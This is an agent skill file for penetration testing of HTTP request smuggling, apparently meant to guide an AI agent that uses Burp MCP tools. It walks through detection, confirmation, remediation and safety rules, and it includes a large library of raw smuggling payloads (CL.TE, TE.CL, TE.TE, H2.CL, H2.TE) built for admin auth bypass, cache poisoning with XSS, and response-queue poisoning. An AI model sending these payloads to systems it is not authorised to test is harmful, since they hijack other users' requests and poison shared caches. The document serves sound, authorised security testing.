---
skill: http-request-smuggling
name: HTTP Request Smuggling Testing
version: 1.0.0
category: injection
severity: critical
owasp: [A06:2021]
cwe: [CWE-444]
tags: [vapt, smuggling, h2, te-cl, cl-te, desync]
mcp_tools: [send_http1_request, send_http2_request, get_proxy_history, get_sitemap, set_active_editor_contents, send_burp_collaborator, get_burp_collaborator_interactions]
inputs: [target, endpoint, proxy_chain, test_user]
outputs: [findings.json, poc/, evidence/]
---

# HTTP Request Smuggling

## Purpose
Detect HTTP request smuggling — desynchronization between front-end
(proxy/CDN) and back-end (app server) via conflicting headers
(`Content-Length` vs `Transfer-Encoding`), malformed requests, or
HTTP/2-specific issues. Enables request hijacking, cache poisoning,
bypass of auth, XSS.

## When to Use
- Any app behind a proxy/CDN (Cloudflare, Akamai, nginx, HAProxy,
  Varnish, AWS ALB, Azure Front Door).
- Any app with HTTP/2 front-end terminating to HTTP/1.1 back-end.
- Any app with HTTP/1.1 front-end.
- Any app where the front-end and back-end disagree on message
  framing.

## Preconditions & Signals
- `Server` header shows proxy + back-end (`nginx`, `envoy`, `Apache`).
- `Via`, `X-Cache`, `X-Varnish`, `CF-Cache-Status` headers.
- Response time differences on `Transfer-Encoding` variations.
- HTTP/2 supported (`HTTP/2` in request line, `:authority`,
  `:path` pseudo-headers).
- Any caching layer (cache poisoning via smuggle).
- `Content-Length` and `Transfer-Encoding` both accepted.

## Agent Workflow

### Phase 0 — Detection
1. **Identify proxy chain** — `Server`, `Via`, `X-Cache`, `X-CDN`,
   `CF-Cache-Status`, `X-Varnish`, `Age`.
2. **Check HTTP/2 support** — send `HTTP/2` request via MCP
   `send_http2_request`. If accepted → HTTP/2-to-1.1 downgrade
   potential.
3. **Test baseline** — normal request works.

### Phase 1 — CL.TE (front-end uses Content-Length, back-end uses Transfer-Encoding)
4. Send:
   ```
   POST / HTTP/1.1
   Host: target
   Content-Length: 6
   Transfer-Encoding: chunked
   
   0
   
   G
   ```
   - Front-end uses CL=6 → forwards all 6 bytes to back-end.
   - Back-end uses TE → treats as chunked → `0\r\n\r\n` ends chunked
     body, then `G` begins new request → back-end waits for more.
   - If back-end responds with a delay (5s timeout), CL.TE confirmed.

### Phase 2 — TE.CL (front-end uses TE, back-end uses CL)
5. Send:
   ```
   POST / HTTP/1.1
   Host: target
   Content-Length: 4
   Transfer-Encoding: chunked
   
   5c
   GPOST / HTTP/1.1
   Content-Type: application/x-www-form-urlencoded
   Content-Length: 15
   
   x=1
   0
   
   
   ```
   - Front-end uses TE → reads chunked body, forwards.
   - Back-end uses CL=4 → reads 4 bytes (`5c\r\n`), interprets rest
     as new request → smuggled GPOST.
   - Observe back-end response.

### Phase 3 — TE.TE (both use TE, but obfuscation bypasses one)
6. Send variants where one parser ignores `Transfer-Encoding`:
   - `Transfer-Encoding: xchunked`
   - `Transfer-Encoding: chunked\r\nTransfer-Encoding: x` (obfuscation)
   - `Transfer-Encoding: chunked\r\nTransfer-Encoding: chunked`
   - `Transfer-Encoding : chunked` (space before colon)
   - `Transfer-Encoding:\tchunked` (tab)
   - `Transfer-Encoding: chunked ` (trailing space)
   - `Transfer-Encoding: CHUNKED` (case)
   - `Transfer-Encoding: chunked\x00` (null)
   - `Transfer-Encoding: chunk\r\n` (missing `ed`)
   - `Transfer-Encoding: chunked\r\nX-Foo: bar`

### Phase 4 — HTTP/2 request smuggling (H2.CL, H2.TE)
7. **H2.CL** — HTTP/2 front-end terminates to HTTP/1.1 back-end;
   `Content-Length` in HTTP/2 body is ignored by front-end but read
   by back-end:
   ```
   POST / HTTP/2
   :method: POST
   :path: /
   :authority: target
   content-length: 6
   
   0
   
   G
   ```
   (Front-end: no CL from HTTP/2 framing → forwards all.
   Back-end: sees CL=6, reads 6 bytes as body; remaining is next
   request.)

8. **H2.TE** — HTTP/2 front-end to HTTP/1.1 back-end; `Transfer-Encoding:
   chunked` in HTTP/2 body:
   ```
   POST / HTTP/2
   :method: POST
   :path: /
   :authority: target
   transfer-encoding: chunked
   
   0
   
   GET /admin HTTP/1.1
   ```

### Phase 5 — Confirm
9. **Timing probe** — send CL.TE payload; measure response time.
   - Back-end times out (5s / 10s) → likely vulnerable.
   - Immediate error → not vulnerable.
10. **Response desync probe** — send payload that would cause back-end
    to return a different response for the next legitimate request.
    - Send smuggle + normal request; observe whether the normal
      request gets a scrambled response.
11. **Cache poisoning** — smuggle a request whose response gets cached
    under another user's URL:
    ```
    GET / HTTP/1.1
    Host: target
    
    0
    
    GET /admin HTTP/1.1
    Host: target
    ```
    Then request `/` from clean client → observe poisoned response.
12. **Auth bypass** — smuggle to access `/admin`:
    ```
    POST /login HTTP/1.1
    ...
    Content-Length: 100
    Transfer-Encoding: chunked
    
    0
    
    GET /admin HTTP/1.1
    Host: target
    Cookie: session=admin
    ```
    (Back-end sees smuggled `GET /admin` with admin cookie — if
    session is shared across users.)
13. **Response splitting via smuggle** — combine with `06`.
14. **Confirm + evidence** — timing, response desync, cache poisoning,
    auth bypass.

## Payload Library

**CL.TE basics**
```
POST / HTTP/1.1
Host: target
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
- Front-end: CL=6 → forwards 6 bytes (`0\r\n\r\nG`).
- Back-end: TE → `0\r\n\r\n` ends body; `G` begins next request.
- Back-end waits for `G` + rest → timeout → CL.TE confirmed.

**CL.TE full request — smuggle admin access**
```
POST / HTTP/1.1
Host: target
Content-Length: 130
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target
Cookie: session=admin
Content-Length: 0
```
(Front-end forwards CL=130 bytes including smuggled `GET /admin`.
Back-end reads TE → `0\r\n\r\n` ends body; `GET /admin ...` becomes
next request.)

**TE.CL basics**
```
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked

5c
GPOST / HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Content-Length: 15

x=1
0


```
- Front-end: TE → reads chunked body.
- Back-end: CL=4 → reads 4 bytes (`5c\r\n`), interprets rest as
  next request → `GPOST / HTTP/1.1 ...`.

**TE.CL with `GPOST`**
- `GPOST` is `GPOST` (GET + POST mixed) — often triggers 400 but
  reveals desync.

**TE.TE — obfuscation**
```
Transfer-Encoding: xchunked
Transfer-Encoding: chunked\r\nTransfer-Encoding: x
Transfer-Encoding: chunked\r\nTransfer-Encoding: chunked
Transfer-Encoding : chunked
Transfer-Encoding:\tchunked
Transfer-Encoding: chunked 
Transfer-Encoding: CHUNKED
Transfer-Encoding: chunked\x00
Transfer-Encoding: chunk\r\n
Transfer-Encoding: chunked\r\nX-Foo: bar
```

**TE.TE full payload — TE recognised by front-end only**
```
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked
Transfer-Encoding: x

5c
GPOST / HTTP/1.1
Host: target
Content-Length: 15

x=1
0


```
- Front-end: TE=chunked → reads chunked body.
- Back-end: TE=x → ignores, uses CL=4 → reads `5c\r\n`, treats rest
  as next request.

**H2.CL — HTTP/2 front-end, HTTP/1.1 back-end**
```http
POST / HTTP/2
:method: POST
:path: /
:authority: target
content-length: 6

0

G
```
(Send via `send_http2_request`. If front-end converts to HTTP/1.1
and back-end uses CL, smuggle succeeds.)

**H2.TE — Transfer-Encoding via HTTP/2**
```http
POST / HTTP/2
:method: POST
:path: /
:authority: target
transfer-encoding: chunked

0

GET /admin HTTP/1.1
Host: target
```

**H2.CL with smuggled request**
```http
POST / HTTP/2
:method: POST
:path: /
:authority: target
content-length: 24

0

GET /admin HTTP/1.1
```
(Content-Length is 24 — the smuggled `GET /admin HTTP/1.1` length.)

**H2 — header injection via `:` pseudo-headers**
```http
POST / HTTP/2
:method: POST
:path: /?x=1
:authority: target
x-forwarded-for: 127.0.0.1
```
(Some front-ends refuse pseudo-headers — others pass through.)

**H2 — CRLF in header values**
```http
POST / HTTP/2
:method: POST
:path: /
:authority: target
foo: bar\r\nTransfer-Encoding: chunked

0
```
(Some HTTP/2 → HTTP/1.1 converters pass CRLF through.)

**Cache poisoning payload**
```
GET / HTTP/1.1
Host: target
Content-Length: 44
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target
```
(Smuggled `GET /admin` gets processed; response may be cached under
`/` — next clean client gets admin page from cache.)

**Cache poisoning — poison specific URL**
```
GET /search?q=x HTTP/1.1
Host: target
Content-Length: 47
Transfer-Encoding: chunked

0

GET /search?q=<script>alert(1)</script> HTTP/1.1
Host: target
```
(Response to smuggled request cached under `/search?q=x` — next user
gets XSS.)

**Auth bypass payload**
```
POST /login HTTP/1.1
Host: target
Content-Length: 200
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target
Cookie: session=<victim-or-admin-session>
```
(Back-end processes `GET /admin` with admin cookie — auth bypass if
the smuggled request uses a shared front-end connection.)

**Response queue poisoning**
```
GET / HTTP/1.1
Host: target
Content-Length: 50
Transfer-Encoding: chunked

0

GET /page1 HTTP/1.1
Host: target
Content-Length: 0

```
(Back-end's response for `GET /` is queued; next user gets
`/page1` response instead of `/` response.)

**Timing probe (safe — no smuggle)**
```
POST / HTTP/1.1
Host: target
Content-Length: 6
Transfer-Encoding: chunked

0

G
```
- If back-end processes `G` as incomplete request → times out (5s).
- If back-end immediately returns 400 → not vulnerable.

**Timing probe — CL.TE with real payload**
```
POST / HTTP/1.1
Host: target
Content-Length: 4
Transfer-Encoding: chunked

1
A
0


```
- Front-end reads TE: 1 byte chunk `A`, then `0\r\n\r\n` ends body.
- Back-end reads CL=4: reads `1\r\nA`.
- Either way, valid-ish.
- Then observe timing / response.

**X-Forwarded-For + smuggle (cache poison by IP)**
```
GET / HTTP/1.1
Host: target
X-Forwarded-For: 127.0.0.1
Content-Length: 40
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target
```

**X-Forwarded-Prefix + smuggle**
```
GET /static/..%2f..%2f HTTP/1.1
Host: target
Content-Length: 40
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target
```

**HTTP/1.1 request with leading whitespace**
```
GET / HTTP/1.1
Host: target
Content-Length: 30
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
```
(Some front-ends strip leading whitespace; back-end reads as new
request.)

**Nested chunked (obfuscation)**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked
Transfer-Encoding: identity
```

**Chunked with extension**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked

5;ext=1
hello
0


```

**Chunk size with leading zeros**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked

00005
hello
0


```

**Chunk size with hex**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked

a
0123456789
0


```
(Hex 0xa = 10 bytes.)

**Chunk size with leading `+` (invalid)**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked

+5
hello
0


```
(Some front-ends reject `+`, back-ends parse. Try.)

**Negative chunk size**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked

-5
hello
0


```

**Chunk size with whitespace**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: chunked

 5
hello
0


```

**Gzip'd transfer-encoding**
```
POST / HTTP/1.1
Host: target
Transfer-Encoding: gzip, chunked
```
(Some parsers handle `chunked` only if first; some handle last.)

**Reverse smuggling — inject via response**
```
(Send request that causes back-end to reflect our input as part of
response — some cases cause front-end to buffer and next client
gets our response.)
```

**HTTP/2 — pseudo-header injection**
```http
POST / HTTP/2
:method: POST
:path: /
:authority: target
:x-forwarded-for: 127.0.0.1
:x-http-method-override: GET
```

**HTTP/2 — concurrent streams (H2C smuggling)**
```
(Send two concurrent HTTP/2 streams with conflicting
Content-Length; front-end multiplexes, back-end doesn't.)
```

**HTTP/1.0 without Host — smuggle with forged Host**
```
GET / HTTP/1.0
Host: target
Content-Length: 40
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: target
```

**Timing side-channel — count**
```
Send N CL.TE probes.
Measure response time per probe.
If any probe times out (5s or 10s) → back-end waiting for smuggle
completion → CL.TE confirmed.
```

## Detection & Validation
| Signal | Meaning |
|---|---|
| 5s/10s timeout on CL.TE payload | CL.TE confirmed |
| Response desync (different response for next request) | Smuggle confirmed |
| Cache poisoning | Critical |
| Auth bypass via smuggled request | Critical |
| Back-end 400 on weird chunk | Not smuggled (rejected) |
| Same response timing | Not vulnerable (or front-end strips) |
| H2.CL accepted → back-end CL | H2.CL confirmed |
| H2.TE accepted → back-end TE | H2.TE confirmed |

## False Positives
- Front-end rejects malformed headers (defence works).
- Back-end rejects both CL and TE (defence works).
- Front-end normalises CL/TE.
- HTTPS-only tunnel prevents injection (if front-end is TLS-terminating
  and strips TE).
- Timeout from network, not back-end.
- Cache disabled (no poisoning).
- WAF blocks.

## Burp MCP Hooks
- `send_http1_request` — for CL.TE / TE.CL / TE.TE payloads.
  **Important:** Burp Repeater may normalise some payloads; use
  `set_active_editor_contents` to construct the exact raw HTTP/1.1
  request (with correct `Content-Length`), then send.
- `send_http2_request` — for H2.CL / H2.TE payloads. **Check if your
  MCP server supports H2 fully** — some only do HTTP/1.1 framing over
  HTTP/2.
- `get_proxy_history` — capture baseline to compare response timing.
- `set_active_editor_contents` — **required** for smuggling payloads
  because most clients auto-add `Content-Length`. You need raw control.
- `send_burp_collaborator` — for OOB (e.g., smuggled request to
  `/collect?data=...`).
- `get_burp_collaborator_interactions` — confirm OOB.
- **Caveat:** Burp MCP may normalise request framing. If smuggling
  fails, test via manual Burp Repeater (raw mode) or `curl
  --http1.1` with raw body.

## Reporting
Endpoint, technique (CL.TE / TE.CL / TE.TE / H2.CL / H2.TE),
payload, timing evidence, response desync evidence, cache poisoning
proof, auth bypass proof, impact (auth bypass, XSS via cache,
data leak), CVSS (critical).

## Remediation
- Front-end and back-end must agree on framing.
- Reject requests with both `Content-Length` and `Transfer-Encoding`
  (or normalise one).
- Reject `Transfer-Encoding` when not `chunked`.
- Reject `Content-Length` if `Transfer-Encoding` present.
- Reject unusual `Transfer-Encoding` values (`xchunked`, `chunked\r\nx`).
- Reject requests with malformed chunk sizes.
- H2 front-end: do not accept `Transfer-Encoding` in HTTP/2.
- H2 front-end: strip `Content-Length` from HTTP/2 → HTTP/1.1
  conversion.
- Use HTTP/2 end-to-end.
- Disable `Content-Length` on HTTP/1.1 connections when possible
  (use chunked only, or HTTP/2 only).
- Keep front-end and back-end versions patched (known CVEs).
- Cache key includes all request fields (Host, headers, cookies).
- Monitor for repeated `Transfer-Encoding` headers / unusual chunk
  sizes.

## Safety & Rules
- Authorized scope only.
- **Smuggling affects other users** — do not test on production
  without coordination.
- Use a test endpoint / staging environment.
- Do not trigger cache poisoning on production — use a disposable
  path.
- Do not smuggle requests that affect real users.
- Stop at proof of desync.
- Do not persist poisoned cache; revert immediately.
- Log every request with timestamp.
- Timeout probes may cause back-end resource exhaustion — rate limit.

## References
- James Kettle (PortSwigger): "HTTP Desync Attacks"
- CWE-444
- OWASP: "HTTP Request Smuggling"
- PortSwigger: "HTTP request smuggling"
- HTTP/2: RFC 7540, RFC 9113

## Card

```markdown
---
skill: http-request-smuggling
card: true
full: full/90-http-request-smuggling.md
severity: critical
---
# HTTP Request Smuggling — Card

## Purpose
Desync front-end/back-end via CL/TE conflict → smuggling, cache
poisoning, auth bypass.

## Load when
- App behind proxy/CDN (Cloudflare, Akamai, nginx, HAProxy)
- HTTP/2 supported
- `Transfer-Encoding` or `Content-Length` accepted
- Caching layer present

## Signals
- `Server`, `Via`, `X-Cache`, `CF-Cache-Status` headers
- HTTP/2 available (`send_http2_request` accepts)
- Both CL and TE accepted in same request

## Top payloads
| Attack | Payload |
|---|---|
| CL.TE timing | `CL: 6` + `TE: chunked` + `0\r\n\r\nG` |
| CL.TE auth bypass | `0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n` |
| TE.CL | `CL: 4` + `TE: chunked` + `5c\r\nGPOST / HTTP/1.1 ...` |
| TE.TE obfuscation | `Transfer-Encoding: xchunked` |
| H2.CL | HTTP/2 + `content-length: 6` + body `0\r\n\r\nG` |
| H2.TE | HTTP/2 + `transfer-encoding: chunked` + `0\r\n\r\nGET /admin` |

## MCP tools
`set_active_editor_contents` (raw HTTP/1.1 — critical for framing),
`send_http1_request`, `send_http2_request` (H2 attacks),
`send_burp_collaborator` (OOB confirm).

**Caveat:** Burp MCP may normalise CL/TE. If smuggle fails, test
with raw Burp Repeater (manual) or `curl --http1.1`.

## Confirmed when
- 5s/10s timeout on CL.TE payload → CL.TE
- Response desync on next request → smuggle confirmed
- Cache poison + next client gets poisoned response → critical
- Smuggled `GET /admin` returns admin content → auth bypass

## Load full skill for
- Full TE obfuscation catalogue
- HTTP/2 specific payloads
- Cache poisoning chains
- Chunk size fuzzing

## Cross-refs
- CRLF → `05` · Response splitting → `06`/`91`
- Host header → `04`/`38`/`92`
- Cache poisoning → `04`/`38`
```